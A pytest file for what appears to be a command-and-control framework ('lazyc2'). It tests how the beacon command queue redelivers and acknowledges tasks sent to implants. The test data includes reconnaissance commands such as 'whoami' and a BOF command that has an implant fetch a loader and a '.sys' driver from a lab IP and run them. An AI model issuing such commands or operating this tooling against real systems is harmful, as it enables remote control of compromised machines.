"""Retained beacon delivery: a command is never lost, only redelivered.

Mirrors the TLA+ model in ``tla/BeaconLifecycleAcked.tla``: the queue keeps
the head until the report acks it, and the same command is handed out again
only after the redelivery timeout, which bounds duplicate execution.
"""

from __future__ import annotations

from types import SimpleNamespace

from lazyc2.beacons import BeaconStore, service
from modules.beacon_history import BeaconHistoryConfig


def _store(tmp_path):
    return BeaconStore(base_dir=tmp_path, history_config=BeaconHistoryConfig(base_dir=tmp_path))


class _Clock:
    """Monotonic clock the test advances by hand."""

    def __init__(self) -> None:
        self.now = 1000.0

    def __call__(self) -> float:
        return self.now


def _runtime(tmp_path):
    return SimpleNamespace(
        store=_store(tmp_path),
        config=SimpleNamespace(),
        connected_clients=set(),
        results={},
        pending_commands={},
        signature_guard=lambda: None,
        encrypt_for=lambda client_id, data: data.decode(),
    )


def test_head_is_redelivered_only_after_timeout(tmp_path, monkeypatch):
    clock = _Clock()
    monkeypatch.setattr(service, "_clock", clock)
    monkeypatch.setattr(service, "_LAST_DELIVERY", {})
    rt = _runtime(tmp_path)
    assert rt.store.enqueue("b1", "whoami") is True

    assert service.send_command(rt, "b1").get_data(as_text=True) == "whoami"
    assert service.send_command(rt, "b1").get_data(as_text=True) == ""

    clock.now += service.REDELIVERY_TIMEOUT_SEC + 1
    assert service.send_command(rt, "b1").get_data(as_text=True) == "whoami"


def test_ack_removes_the_command_and_stops_redelivery(tmp_path, monkeypatch):
    clock = _Clock()
    monkeypatch.setattr(service, "_clock", clock)
    monkeypatch.setattr(service, "_LAST_DELIVERY", {})
    rt = _runtime(tmp_path)
    assert rt.store.enqueue("b1", "id") is True

    assert service.send_command(rt, "b1").get_data(as_text=True) == "id"
    assert rt.store.ack("b1", "id") is True

    clock.now += service.REDELIVERY_TIMEOUT_SEC + 1
    assert service.send_command(rt, "b1").get_data(as_text=True) == ""


def test_ack_ignores_commands_that_were_never_queued(tmp_path):
    store = _store(tmp_path)
    assert store.enqueue("b1", "id") is True
    assert store.ack("b1", "never-queued") is False
    assert store.peek_next("b1") == "id"


def test_ack_matches_bof_url_when_the_beacon_echoes_the_base_command(tmp_path):
    store = _store(tmp_path)
    full = "bof:https://192.168.122.1:4444/bof/blister_loader http://192.168.122.1:8080/bof/blister.sys,blister"
    assert store.enqueue("b1", full) is True
    assert store.enqueue("b1", "whoami /all") is True
    assert store.ack("b1", "bof:https://192.168.122.1:4444/bof/blister_loader") is True
    assert store.peek_next("b1") == "whoami /all"


def test_peek_keeps_the_command_until_ack(tmp_path):
    store = _store(tmp_path)
    assert store.enqueue("b1", "whoami") is True
    assert store.peek_next("b1") == "whoami"
    assert store.peek_next("b1") == "whoami"
    assert store.ack("b1", "whoami") is True
    assert store.peek_next("b1") is None


def test_configured_timeout_overrides_the_default(tmp_path, monkeypatch):
    clock = _Clock()
    monkeypatch.setattr(service, "_clock", clock)
    monkeypatch.setattr(service, "_LAST_DELIVERY", {})
    rt = _runtime(tmp_path)
    rt.config = SimpleNamespace(beacon_redelivery_timeout_sec=5)
    assert rt.store.enqueue("b1", "id") is True

    assert service.send_command(rt, "b1").get_data(as_text=True) == "id"
    clock.now += 6
    assert service.send_command(rt, "b1").get_data(as_text=True) == "id"


def test_id_capable_client_gets_a_stable_envelope_id(tmp_path, monkeypatch):
    clock = _Clock()
    monkeypatch.setattr(service, "_clock", clock)
    monkeypatch.setattr(service, "_LAST_DELIVERY", {})
    monkeypatch.setattr(service, "_ID_CAPABLE", {"b1"})
    rt = _runtime(tmp_path)
    assert rt.store.enqueue("b1", "whoami") is True

    first = service.send_command(rt, "b1").get_data(as_text=True)
    assert first.startswith("LZID:")
    delivery_id, _, inner = first[5:].partition(":")
    assert inner == "whoami"

    clock.now += service.REDELIVERY_TIMEOUT_SEC + 1
    second = service.send_command(rt, "b1").get_data(as_text=True)
    assert second == first

    assert rt.store.ack("b1", "whoami") is True
    assert rt.store.peek_next("b1") is None


def test_legacy_client_never_gets_an_envelope(tmp_path, monkeypatch):
    clock = _Clock()
    monkeypatch.setattr(service, "_clock", clock)
    monkeypatch.setattr(service, "_LAST_DELIVERY", {})
    monkeypatch.setattr(service, "_ID_CAPABLE", set())
    rt = _runtime(tmp_path)
    assert rt.store.enqueue("b1", "whoami") is True
    assert service.send_command(rt, "b1").get_data(as_text=True) == "whoami"
